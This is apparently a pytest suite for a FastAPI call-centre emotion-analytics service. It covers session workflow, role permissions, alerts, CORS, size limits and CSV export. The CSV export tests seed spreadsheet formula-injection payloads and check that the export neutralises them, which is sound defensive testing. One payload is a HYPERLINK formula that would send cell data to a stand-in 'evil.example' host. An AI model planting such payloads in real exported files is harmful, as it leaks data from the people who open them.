"""End-to-end workflow tests: sessions, QA reviews, alerts, analytics and export (SQLite)."""

import csv
from datetime import datetime, timedelta
import io
import time

from fastapi.testclient import TestClient
import pytest

from app.config import settings

from helpers import anger, neutral, new_session, post_events, win


def test_health(client: TestClient):
    resp = client.get("/health")
    assert resp.status_code == 200
    assert resp.json()["status"] == "ok"


def test_seed_matches_live_computation(client: TestClient, headers):
    sessions = client.get("/api/sessions", headers=headers["qa"]).json()
    billing = next(s for s in sessions if s["title"].startswith("Billing Dispute"))
    # 5 overlapping windows from 0 to 14 s: speech is their union (14 s), not their sum (30 s).
    assert billing["duration_s"] == 14.0
    assert billing["speech_s"] == 14.0
    assert billing["flagged"] is True
    assert billing["status"] == "completed"
    # Timezone-aware UTC even on SQLite, so a browser never reads it as local time.
    assert datetime.fromisoformat(billing["started_at"].replace("Z", "+00:00")).utcoffset() == timedelta(0)


def test_session_ingestion_alert_and_qa_workflow(client: TestClient, headers):
    agent, qa = headers["agent"], headers["qa"]
    sid = new_session(client, agent, "Live EN Escalation Test")

    resp = post_events(client, agent, sid, [
        win(0.0, "emotion", "anger", 0.78, (0.78, 0.05, 0.12, 0.05)),
        win(2.0, "emotion", "anger", 0.85, (0.85, 0.02, 0.08, 0.05)),
    ])
    assert resp.status_code == 200, resp.text
    data = resp.json()
    assert data["ingested"] == 2
    assert data["session"]["flagged"] is True
    assert data["session"]["overall_emotion"] == "anger"
    assert data["session"]["event_count"] == 2
    assert data["session"]["transcript_count"] == 0
    assert len(data["triggered_alerts"]) == 1
    alert = data["triggered_alerts"][0]
    assert (alert["window_start_s"], alert["window_end_s"]) == (0.0, 8.0)

    # Reviews are only for completed sessions.
    assert client.post(f"/api/sessions/{sid}/reviews", headers=qa, json={"score": 3}).status_code == 409

    comp = client.post(f"/api/sessions/{sid}/complete", headers=agent, json={"duration_s": 8.0})
    assert comp.status_code == 200
    assert comp.json()["status"] == "completed"

    assert client.post(f"/api/sessions/{sid}/reviews", headers=agent, json={"score": 5}).status_code == 403
    rev = client.post(f"/api/sessions/{sid}/reviews", headers=qa,
                      json={"score": 3, "status": "escalated", "notes": "Needs follow-up"})
    assert rev.status_code == 201
    assert rev.json()["score"] == 3
    assert rev.json()["reviewer_name"].startswith("Minh Anh")

    detail = client.get(f"/api/sessions/{sid}", headers=qa).json()
    assert detail["latest_review_status"] == "escalated"
    assert detail["transcript_count"] == 0
    assert "transcripts" not in detail
    assert len(detail["events"]) == 2 and len(detail["alerts"]) == 1

    ack = client.patch(f"/api/alerts/{alert['id']}/ack", headers=qa)
    assert ack.status_code == 200
    assert ack.json()["acknowledged"] is True
    first_ack = ack.json()["acknowledged_at"]
    # Acknowledging again changes nothing.
    again = client.patch(f"/api/alerts/{alert['id']}/ack", headers=headers["admin"]).json()
    assert again["acknowledged_at"] == first_ack
    assert again["acknowledged_by"] == ack.json()["acknowledged_by"]
    me = client.get("/api/auth/me", headers=qa).json()
    assert ack.json()["acknowledged_by_name"] == me["full_name"]
    assert again["acknowledged_by_name"] == me["full_name"]  # shown as "Acknowledged by …"
    listed = client.get("/api/alerts", headers=qa).json()
    assert next(a for a in listed if a["id"] == alert["id"])["acknowledged_by_name"] == me["full_name"]
    assert client.patch(f"/api/alerts/{alert['id']}/ack", headers=agent).status_code == 403


def test_session_lifecycle(client: TestClient, headers):
    agent = headers["agent"]
    sid = new_session(client, agent)
    assert post_events(client, agent, sid, [neutral(0.0), neutral(2.0)]).status_code == 200

    # duration_s never goes below the last window's end; speech_s cannot exceed the duration.
    bad = client.post(f"/api/sessions/{sid}/complete", headers=agent, json={"speech_s": 99.0})
    assert bad.status_code == 422
    assert bad.json()["detail"][0]["loc"] == ["body", "speech_s"]  # same shape as validation errors
    # Clients round both times to 0.01 s, so an all-speech file can send speech_s one step above
    # duration_s (120.18 vs 120.17): accepted and clamped, so the session can still be completed.
    done = client.post(f"/api/sessions/{sid}/complete", headers=agent,
                       json={"duration_s": 1.0, "speech_s": 8.01}).json()
    assert done["duration_s"] == 8.0
    assert done["speech_s"] == 8.0
    assert done["event_count"] == 2

    # Completed is final: no more windows, and completing again returns it unchanged.
    assert post_events(client, agent, sid, [anger(4.0), anger(6.0)]).status_code == 409
    again = client.post(f"/api/sessions/{sid}/complete", headers=agent, json={"duration_s": 50.0}).json()
    assert again["ended_at"] == done["ended_at"]
    assert again["duration_s"] == 8.0


def test_agent_session_isolation(client: TestClient, headers):
    s1 = client.get("/api/sessions", headers=headers["agent"]).json()
    s2 = client.get("/api/sessions", headers=headers["agent2"]).json()
    assert s1 and s2
    assert all(s["agent_name"].startswith("Nguyen Hung") for s in s1)
    assert all(s["agent_name"].startswith("Claire Dupont") for s in s2)
    other = s2[0]["id"]
    assert client.get(f"/api/sessions/{other}", headers=headers["agent"]).status_code == 403
    assert client.get(f"/api/sessions/{other}", headers=headers["qa"]).status_code == 200

    # Writes to another agent's session are refused too (QA can read but not write).
    sid = new_session(client, headers["agent2"])
    assert post_events(client, headers["agent"], sid, [neutral(0.0)]).status_code == 403
    assert post_events(client, headers["qa"], sid, [neutral(0.0)]).status_code == 403
    assert client.post(f"/api/sessions/{sid}/complete", headers=headers["agent"]).status_code == 403


def test_list_filters_are_validated(client: TestClient, headers):
    qa = headers["qa"]
    assert client.get("/api/sessions?emotion=angry", headers=qa).status_code == 422
    assert client.get("/api/sessions?language=de", headers=qa).status_code == 422
    flagged = client.get("/api/sessions?flagged=true", headers=qa).json()
    assert flagged and all(s["flagged"] for s in flagged)


def test_analytics_overview(client: TestClient, headers):
    # An empty session must not drag the emotion distribution below 1.
    new_session(client, headers["agent"], "Empty session")
    qa_view = client.get("/api/analytics/overview", headers=headers["qa"]).json()
    assert qa_view["total_sessions"] >= 4
    assert abs(sum(qa_view["emotion_distribution"].values()) - 1.0) < 1e-3
    assert qa_view["active_sessions"] >= 1
    assert qa_view["report_timezone"] == settings.report_timezone  # named in the trend chart title

    agent_view = client.get("/api/analytics/overview", headers=headers["agent2"]).json()
    assert agent_view["total_sessions"] < qa_view["total_sessions"]
    assert [a["agent_name"] for a in agent_view["agent_stats"]] == ["Claire Dupont (Agent FR)"]


def test_csv_export_escapes_formulas(client: TestClient, headers):
    leading = new_session(client, headers["agent"], '=HYPERLINK("http://evil.example/?"&A1,"click")')
    # Spreadsheets in decimal-comma locales (fr, vi) split on ";", where quoting does not protect.
    for title in ("x;=HYPERLINK(CHAR(104)&A2);", 'x;"=1+1;', "x; =1+1", "x\n=1+1", "x\t@SUM(A1)"):
        new_session(client, headers["agent"], title)
    assert client.get("/api/analytics/export.csv", headers=headers["agent"]).status_code == 403
    resp = client.get("/api/analytics/export.csv", headers=headers["qa"])
    assert resp.status_code == 200
    assert resp.text.startswith("\ufeff")  # UTF-8 BOM so Excel shows accents correctly
    rows = {row[0]: row for row in csv.reader(io.StringIO(resp.text.lstrip("\ufeff")))}
    assert rows["session_id"][:3] == ["session_id", "title", "agent"]
    assert rows[leading][1].startswith("'=HYPERLINK(")
    for delimiter in ",;\t":
        for row in csv.reader(io.StringIO(resp.text.lstrip("\ufeff")), delimiter=delimiter):
            assert not [cell for cell in row if cell.lstrip(' "').startswith(("=", "+", "-", "@"))]


def test_csv_leaves_the_shares_of_a_call_without_analysed_speech_empty(client: TestClient, headers):
    silent = new_session(client, headers["agent"], "Silent call")
    angry = new_session(client, headers["agent"], "Angry call")
    post_events(client, headers["agent"], angry, [anger(0)])
    resp = client.get("/api/analytics/export.csv", headers=headers["qa"])
    rows = {row["session_id"]: row for row in csv.DictReader(io.StringIO(resp.text.lstrip("\ufeff")))}
    shares = [f"{e}_share" for e in ("anger", "happiness", "neutral", "sadness")]
    assert [rows[silent][s] for s in shares] == [""] * 4  # unknown, not 0
    assert float(rows[angry]["anger_share"]) > 0


def test_names_of_only_spaces_are_refused(client: TestClient, headers):
    new_user = {"email": "blank@example.com", "full_name": "   ", "password": "demo-password"}
    assert client.post("/api/auth/users", headers=headers["admin"], json=new_user).status_code == 422
    assert client.post("/api/sessions", headers=headers["agent"], json={"title": "  "}).status_code == 422
    resp = client.post("/api/sessions", headers=headers["agent"], json={"title": "  Trimmed  "})
    assert resp.json()["title"] == "Trimmed"


def test_alert_rules_admin_only(client: TestClient, headers):
    assert client.get("/api/alert-rules", headers=headers["agent"]).status_code == 403
    rules = client.get("/api/alert-rules", headers=headers["qa"]).json()
    rule_id = rules[0]["id"]
    assert client.patch(f"/api/alert-rules/{rule_id}", headers=headers["qa"], json={"name": "x"}).status_code == 403
    assert client.patch(f"/api/alert-rules/{rule_id}", headers=headers["admin"],
                        json={"min_confidence": 1.5}).status_code == 422
    resp = client.patch(f"/api/alert-rules/{rule_id}", headers=headers["admin"], json={"name": "Renamed"})
    assert resp.status_code == 200 and resp.json()["name"] == "Renamed"
    client.patch(f"/api/alert-rules/{rule_id}", headers=headers["admin"], json={"name": rules[0]["name"]})


def test_alert_list_is_scoped_and_filterable(client: TestClient, headers):
    sid = new_session(client, headers["agent2"], "Agent 2 anger")
    alert_id = post_events(client, headers["agent2"], sid, [anger(0), anger(2)]).json()["triggered_alerts"][0]["id"]

    mine = client.get("/api/alerts", headers=headers["agent"]).json()
    assert mine and all(a["agent_name"].startswith("Nguyen Hung") for a in mine)
    assert alert_id not in {a["id"] for a in mine}
    theirs = client.get("/api/alerts", headers=headers["agent2"]).json()
    assert alert_id in {a["id"] for a in theirs}

    open_ids = {a["id"] for a in client.get("/api/alerts?acknowledged=false", headers=headers["qa"]).json()}
    assert alert_id in open_ids
    client.patch(f"/api/alerts/{alert_id}/ack", headers=headers["qa"])
    acked = client.get("/api/alerts?acknowledged=true", headers=headers["qa"]).json()
    assert alert_id in {a["id"] for a in acked} and all(a["acknowledged"] for a in acked)


def test_session_list_filters(client: TestClient, headers):
    qa = headers["qa"]
    fr = client.get("/api/sessions?language=fr", headers=qa).json()
    assert fr and all(s["language"] == "fr" for s in fr)
    cli = client.get("/api/sessions?source=cli", headers=qa).json()
    assert cli and all(s["source"] == "cli" for s in cli)
    agent2_id = fr[0]["agent_id"]
    # Agents only ever see their own sessions, whatever they put in the query.
    own = client.get(f"/api/sessions?agent_id={agent2_id}", headers=headers["agent"]).json()
    assert own and all(s["agent_name"].startswith("Nguyen Hung") for s in own)


def test_only_agents_create_sessions_and_nobody_reviews_their_own(client: TestClient, headers):
    for role in ("qa", "admin"):
        assert client.post("/api/sessions", headers=headers[role], json={}).status_code == 403

    # An agent later promoted to QA cannot review, acknowledge or keep writing to their own sessions.
    user = client.post("/api/auth/users", headers=headers["admin"],
                       json={"email": "promoted@mtkd4ser.com", "full_name": "Promoted", "password": "secret-123"}).json()
    login = lambda: {"Authorization": "Bearer " + client.post(  # noqa: E731
        "/api/auth/login", json={"email": "promoted@mtkd4ser.com", "password": "secret-123"}).json()["access_token"]}
    as_agent = login()
    done = new_session(client, as_agent)
    alert_id = post_events(client, as_agent, done, [anger(0), anger(2)]).json()["triggered_alerts"][0]["id"]
    assert client.post(f"/api/sessions/{done}/complete", headers=as_agent).status_code == 200  # no body is fine
    still_open = new_session(client, as_agent)
    client.patch(f"/api/auth/users/{user['id']}", headers=headers["admin"], json={"role": "qa"})
    as_qa = login()
    assert client.post(f"/api/sessions/{done}/reviews", headers=as_qa, json={"score": 5}).status_code == 403
    assert client.patch(f"/api/alerts/{alert_id}/ack", headers=as_qa).status_code == 403
    assert post_events(client, as_qa, still_open, [neutral(0)]).status_code == 403
    assert client.post(f"/api/sessions/{still_open}/complete", headers=as_qa).status_code == 403


def test_admin_can_end_any_session_but_not_add_windows_to_it(client: TestClient, headers):
    sid = new_session(client, headers["agent"])
    # Windows from anyone but the recording agent would be attributed to that agent.
    assert post_events(client, headers["admin"], sid, [neutral(0)]).status_code == 403
    assert client.post(f"/api/sessions/{sid}/complete", headers=headers["admin"]).status_code == 200


def test_unknown_ids_are_404(client: TestClient, headers):
    qa, admin = headers["qa"], headers["admin"]
    missing = "00000000-0000-0000-0000-000000000000"
    assert client.get(f"/api/sessions/{missing}", headers=qa).status_code == 404
    assert client.get(f"/api/sessions/{missing}/transcripts", headers=qa).status_code == 404
    assert post_events(client, headers["agent"], missing, [neutral(0)]).status_code == 404
    assert client.post(
        f"/api/sessions/{missing}/transcripts",
        headers=headers["agent"],
        json={"turns": [{"client_turn_id": "t1", "speaker": "customer", "locale": "en-US",
                         "text": "Hi", "start_ms": 0, "end_ms": 1000}]},
    ).status_code == 404
    assert client.post(f"/api/sessions/{missing}/complete", headers=headers["agent"]).status_code == 404
    assert client.post(f"/api/sessions/{missing}/reviews", headers=qa, json={"score": 3}).status_code == 404
    assert client.patch(f"/api/alerts/{missing}/ack", headers=qa).status_code == 404
    assert client.patch(f"/api/alert-rules/{missing}", headers=admin, json={"name": "x"}).status_code == 404
    assert client.patch(f"/api/auth/users/{missing}", headers=admin, json={"full_name": "x"}).status_code == 404


def test_alert_rule_rejects_nulls(client: TestClient, headers):
    rule_id = client.get("/api/alert-rules", headers=headers["qa"]).json()[0]["id"]
    assert client.patch(f"/api/alert-rules/{rule_id}", headers=headers["admin"], json={"name": None}).status_code == 422


def test_cors_preflight(client: TestClient):
    def preflight(origin: str):
        return client.options("/api/sessions", headers={
            "Origin": origin, "Access-Control-Request-Method": "POST",
            "Access-Control-Request-Headers": "authorization,content-type"})

    ext = "chrome-extension://" + "a" * 32
    assert preflight(ext).headers.get("access-control-allow-origin") == ext
    assert preflight("http://localhost:5173").headers.get("access-control-allow-origin") == "http://localhost:5173"
    assert "access-control-allow-origin" not in preflight("https://evil.example").headers


def test_event_fields_round_trip(client: TestClient, headers):
    sid = new_session(client, headers["agent"])
    post_events(client, headers["agent"], sid, [
        win(4.0, "uncertain", probs=(0.1, 0.4, 0.2, 0.3)),
        win(0.0, "emotion", "sadness", 0.7, (0.05, 0.15, 0.1, 0.7)),
        win(2.0, "skipped"),
    ])
    events = client.get(f"/api/sessions/{sid}", headers=headers["agent"]).json()["events"]
    assert [(e["start_s"], e["state"]) for e in events] == [(0.0, "emotion"), (2.0, "skipped"), (4.0, "uncertain")]
    first = events[0]
    assert (first["emotion"], first["confidence"]) == ("sadness", 0.7)
    assert (first["prob_anger"], first["prob_happiness"], first["prob_neutral"], first["prob_sadness"]) == (0.05, 0.15, 0.1, 0.7)
    assert events[1]["prob_anger"] is None and events[2]["emotion"] is None


def test_oversized_bodies_are_rejected_before_parsing(client: TestClient, headers):
    huge = b'{"email": "a@b.com", "password": "' + b"x" * (3 * 1024 * 1024) + b'"}'
    assert client.post("/api/auth/login", content=huge, headers={"Content-Type": "application/json"}).status_code == 413


def test_anonymous_sign_in_bodies_have_a_small_limit(client: TestClient):
    """2 MB of made-up fields took most of a second to parse and refuse, before any throttling."""
    many = {f"k{i}": 0 for i in range(10_000)}
    assert client.post("/api/auth/login", json=many).status_code == 413
    assert client.post("/api/sessions", json=many).status_code != 413  # batches still fit


def test_chunked_oversized_body_gets_413_with_cors(client: TestClient):
    def chunks():
        for _ in range(3):
            yield b"x" * (1024 * 1024)
    resp = client.post("/api/auth/login", content=chunks(),
                       headers={"Content-Type": "application/json", "Origin": "http://localhost:5173"})
    assert resp.status_code == 413
    assert resp.headers.get("access-control-allow-origin") == "http://localhost:5173"


def test_session_and_alert_lists_come_in_pages(client: TestClient, headers):
    qa = headers["qa"]
    for i in range(3):
        sid = new_session(client, headers["agent"], f"Paged {i}")
        post_events(client, headers["agent"], sid, [anger(0), anger(2)])
    everything = [s["id"] for s in client.get("/api/sessions?limit=500", headers=qa).json()]
    pages = [s["id"] for off in range(0, len(everything), 2)
             for s in client.get(f"/api/sessions?limit=2&offset={off}", headers=qa).json()]
    assert pages == everything  # pages join up: no row twice, none missing
    alerts = [a["id"] for a in client.get("/api/alerts?limit=500", headers=qa).json()]
    assert [a["id"] for a in client.get("/api/alerts?limit=1&offset=1", headers=qa).json()] == alerts[1:2]
    assert client.get("/api/sessions?limit=0", headers=qa).status_code == 422
    assert client.get("/api/alerts?limit=501", headers=qa).status_code == 422


def test_nul_characters_are_a_validation_error(client: TestClient, headers):
    # PostgreSQL text columns refuse NUL; SQLite would store it, so only validation shows here.
    resp = client.post("/api/sessions", headers=headers["agent"], json={"title": "a\x00b"})
    assert resp.status_code == 422
    assert resp.json()["detail"][0]["loc"][-1] == "title"
    sid = new_session(client, headers["agent"], "NUL turn")
    turn = {"speaker": "customer", "locale": "en-US", "start_ms": 0, "end_ms": 500}
    resp = client.post(f"/api/sessions/{sid}/transcripts", headers=headers["agent"], json={"turns": [
        {**turn, "client_turn_id": "ok", "text": "hi"}, {**turn, "client_turn_id": "bad", "text": "h\x00i"}]})
    # The index names the turn, so the extension drops only that one.
    assert resp.status_code == 422 and resp.json()["detail"][0]["loc"][:3] == ["body", "turns", 1]


def test_csv_safe_takes_linear_time_on_long_runs_of_line_breaks():
    from app.routers.qa import csv_safe

    started = time.perf_counter()
    assert csv_safe("x" + "\n" * 20_000 + "=1").endswith("\n'=1")
    csv_safe("x" + "\n" * 20_000 + "y")
    assert time.perf_counter() - started < 1  # milliseconds; several seconds when quadratic
    for text in ('x;"=1', "x; \t=1", "x;\u00a0=1", 'x\n" "=1'):
        assert "'=1" in csv_safe(text)


@pytest.mark.parametrize("text", ["=1", " =1", "\u00a0 @x", "\t=1", "-1"])
def test_csv_safe_guards_a_formula_at_the_start_even_after_spaces(text):
    from app.routers.qa import csv_safe

    assert csv_safe(text).startswith("'")
    assert csv_safe("  a = b") == "  a = b"
